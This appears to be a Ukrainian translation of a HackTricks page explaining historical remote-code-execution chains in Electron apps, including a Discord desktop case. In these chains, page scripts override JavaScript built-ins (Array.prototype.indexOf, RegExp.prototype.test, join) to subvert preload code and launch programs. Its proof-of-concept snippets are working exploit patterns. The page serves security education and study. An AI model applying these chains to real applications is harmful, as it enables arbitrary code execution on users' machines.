# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE в Electron через contextIsolation за допомогою коду preload

{{#include ../../banners/hacktricks-training.md}}

Це **історичні ланцюжки** , у яких код preload використовував спільні JavaScript-інтринсики або привілейовані API разом із контрольованим зловмисником вмістом renderer. Коли ізоляцію контексту ввімкнено, preload і сторінка зазвичай працюють в окремих JavaScript-реалмах, тож перевизначення прототипів на сторінці автоматично не впливають на об’єкти preload. Перевірте ланцюжок для точної версії Electron/застосунку та реалізації bridge.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Приклад 1

Приклад із [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Цей код відкриває посилання http(s) у браузері за замовчуванням:

![RCE в Electron через contextIsolation за допомогою коду preload — приклад 1: цей код відкриває посилання http(s) у браузері за замовчуванням](<../../images/image (768).png>)

У вразливому історичному застосунку навігація до локального файла, наприклад `file:///C:/Windows/System32/calc.exe`, могла призвести до запуску через ОС; призначенням `SAFE_PROTOCOLS.indexOf` було запобігти цьому.

Отже, зловмисник міг впровадити цей код JS через XSS або довільну навігацію сторінки:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Оскільки виклик `SAFE_PROTOCOLS.indexOf` завжди повертатиме 1337, зловмисник може обійти захист і запустити калькулятор. Фінальний експлойт:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Перегляньте оригінальні слайди, щоб дізнатися про інші способи запуску програм без запиту дозволу.<sup>[[1]](#references)</sup>

В історичному ланцюжку Discord також розглядалося завантаження через UNC-подібний шлях `file://127.0.0.1/electron/rce.jar` як інший потенційний шлях виконання; перевірте, чи доступний він у точній збірці Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Приклад 2: RCE у застосунку Discord

Приклад із [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Перевіряючи скрипти preload, я виявив, що Discord надає вебсторінці функцію, яка дає змогу викликати деякі дозволені модулі через `DiscordNative.nativeModules.requireModule('MODULE-NAME')`.\
Тут я не міг безпосередньо використовувати модулі, придатні для RCE, наприклад модуль _child_process_ , але **знайшов код, за допомогою якого можна досягти RCE, перевизначивши вбудовані методи JavaScript** та втрутившись у виконання відкритого модуля.

Нижче наведено PoC. Мені вдалося підтвердити, що застосунок **calc** **відкривається** , коли я в**икликаю функцію `getGPUDriverVersions`** , визначену в модулі «_discord_utils_», з devTools, одночасно **перевизначаючи `RegExp.prototype.test` і `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Функція `getGPUDriverVersions` намагається запустити програму за допомогою бібліотеки «_execa_», як показано нижче:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Зазвичай _execa_ намагається запустити «_nvidia-smi.exe_», указаний у змінній `nvidiaSmiPath`, однак через перевизначені `RegExp.prototype.test` і `Array.prototype.join` **аргумент замінюється на «**_**calc**_**під час внутрішньої обробки**_ **у _execa**.

Зокрема, аргумент підмінюється через вплив на шляхи визначення команди та обробки аргументів в історичному парсері `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Electron: зловживання відсутністю ізоляції контексту — CureCon (англ.)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE у настільному застосунку Discord](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — ізоляція контексту](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Ревізія парсера `node-cross-spawn` і точні шляхи, використані в ланцюжку (рядки 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
